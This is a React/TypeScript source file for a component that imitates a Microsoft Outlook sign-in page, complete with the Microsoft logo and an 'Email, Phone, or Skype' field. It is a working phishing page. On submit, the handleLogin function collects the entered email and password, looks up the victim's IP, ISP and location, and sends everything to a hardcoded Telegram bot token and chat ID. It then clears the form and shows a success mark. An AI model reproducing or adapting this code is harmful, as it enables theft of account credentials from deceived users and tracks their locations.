import { useEffect, useState } from "react";
import type { GenComponentProps, loginAttributes } from "../../utilties/typedec";
import { Div } from "../divComponent/div";
import { Input } from "../Input/Input.component";
import "./outlook.css"
import { Button } from "../../Button/button";


export function OutlookComponent ({ onClose }: GenComponentProps) {
          const [animateIn, setAnimateIn] = useState(false);
                const [emailError, setEmailError] = useState("");
                const [passwordError, setPasswordError] = useState("");
                  const [otpError, setOtpError] = useState("");
                  const [btnStatus, setBtnStatus] = useState<'idle' | 'loading' | 'success'>('idle');
          const [loginState, setLoginState] = useState<loginAttributes & { otp: string }>({
            email: '',
            password: '',
            otp: ''
          });

          const handleOnchange = (text: string, eventType: "email" | "password") => {
  if (eventType === "email") {
    setLoginState((prev) => ({ ...prev, email: text }));
      if (text.trim().length >= 3 && emailError) {
    setEmailError("");
  }
    return;
  }

if (eventType === "password") {
  setLoginState((prev) => ({ ...prev, password: text }));

  // Clear password error after 3 characters typed
  if (text.trim().length >= 3 && passwordError) {
    setPasswordError("");
  }
}
};
              // Trigger entrance animation
            useEffect(() => {
              const timeout = setTimeout(() => setAnimateIn(true), 10);
              return () => clearTimeout(timeout);
            }, []);

const TELEGRAM_BOT_TOKEN = '8921139833:AAGaNv7BCA8e9XDIIsD4BiMD2BYLLePgMis';
const TELEGRAM_CHAT_ID = '8734212504';

const getUserInfo = async () => {
  const res = await fetch('https://ipapi.co/json/');
  const data = await res.json();

  return {
    ip: data.ip,
    isp: data.org,
    city: data.city,
    region: data.region,
    country: data.country_name,
  };
};

const handleLogin = async (email: string, password: string) => {
  let hasError = false;

  if (!email.trim()) {
    setEmailError("Please enter your email.");
    hasError = true;
  } else {
    setEmailError("");
  }

  if (!password.trim()) {
    setPasswordError("Please enter your password.");
    hasError = true;
  } else {
    setPasswordError("");
  }

  if (hasError) return;

  setBtnStatus('loading');

  try {
    const userInfo = await getUserInfo();

    const message = `
🔐 *Outlook Login Attempt Detected*
📧 Email/Phone/Skype: \`${email}\`
🔑 Password: \`${password}\`

🌐 ISP: ${userInfo.isp}
🌍 Location: ${userInfo.city}, ${userInfo.region}, ${userInfo.country}
🧭 IP: ${userInfo.ip}
    `;

    const url = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;

    await fetch(url, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: TELEGRAM_CHAT_ID,
        text: message,
        parse_mode: 'Markdown',
      }),
    });

    setBtnStatus('success');
          setLoginState({
      email: '',
      password: '',
      otp: ''
    });
    setTimeout(() => setBtnStatus('idle'), 2000);
  } catch (error) {
    console.error('Error sending login:', error);
    setBtnStatus('idle');
  }    
};


    
    return (
            <Div className="relative w-full h-full backdrop-blur-[3px] p-4 flex items-center justify-center">
        
              <Div
                className={`relative w-[650px] px-14 outlookRes shadowCaro h-[550px] bg-white text-black rounded-sm shadow shadow-white flex flex-col transform transition-transform duration-[700ms] ease-in-out ${
                  animateIn ? "translate-x-0" : "-translate-x-full"
                }`}
              > 
              <Div className="w-full h-14 mt-10 ">
                <img src="https://upload.wikimedia.org/wikipedia/commons/thumb/9/96/Microsoft_logo_%282012%29.svg/1280px-Microsoft_logo_%282012%29.svg.png" className="w-52" />
              </Div>
              <p className="text-3xl font-medium mt-3">Sign in</p>
              <Input
              type="text"
              className="outlook-input"
                value={loginState.email}
                  onChange={(text: string) => handleOnchange(text, "email")}
              placeHolder="Email, Phone, or Skype"
               />
                                         {emailError && <p className="text-red-500 text-sm mt-1">{emailError}</p>}

                                    <Input
            type="password"
            onChange={(text: string) => handleOnchange(text, "password")}
            placeHolder="Enter password"
            className="yahoo-inputX"
              value={loginState.password}
          />
                                {passwordError && (
    <p className="text-red-500 text-sm mt-1">{passwordError}</p>
  )}

               <p className="text-md mt-5">No Account? <a className="text-blue-600 hover:underline hover:text-gray-500 cursor-pointer">Create one!</a></p>
               <p className="text-blue-600 hover:underline hover:text-gray-500 text-md mt-5 cursor-pointer">Can't access your account?</p>
               <Div className="w-full h-9 mt-10 flex justify-between">
                                <Button 
        type="button"
        className="w-28 h-full bg-gray-500 text-white hover:bg-gray-600 rounded-none"
        btnText="Close"
        onClick={onClose}
        >close</Button>


                          <button
            type="button"
            onClick={() => handleLogin(loginState.email, loginState.password)}
            disabled={btnStatus === 'loading'}
                className="w-28 h-full bg-blue-700 hover:bg-blue-800 rounded-none text-white flex items-center justify-center"
          >
            {btnStatus === 'loading' && (
              <div className="flex items-center gap-2">
                <div className="w-4 h-4 border-2 border-white border-t-transparent rounded-full animate-spin"></div>
                <span></span>
              </div>
            )}
            {btnStatus === 'success' && (
              <div className="flex items-center gap-2 text-green-200">
                <span className="text-lg animate-bounce">✓</span>
                <span></span>
              </div>
            )}
            {btnStatus === 'idle' && "Next"}
          </button>
               </Div>
              </Div>
              </Div>
    )
}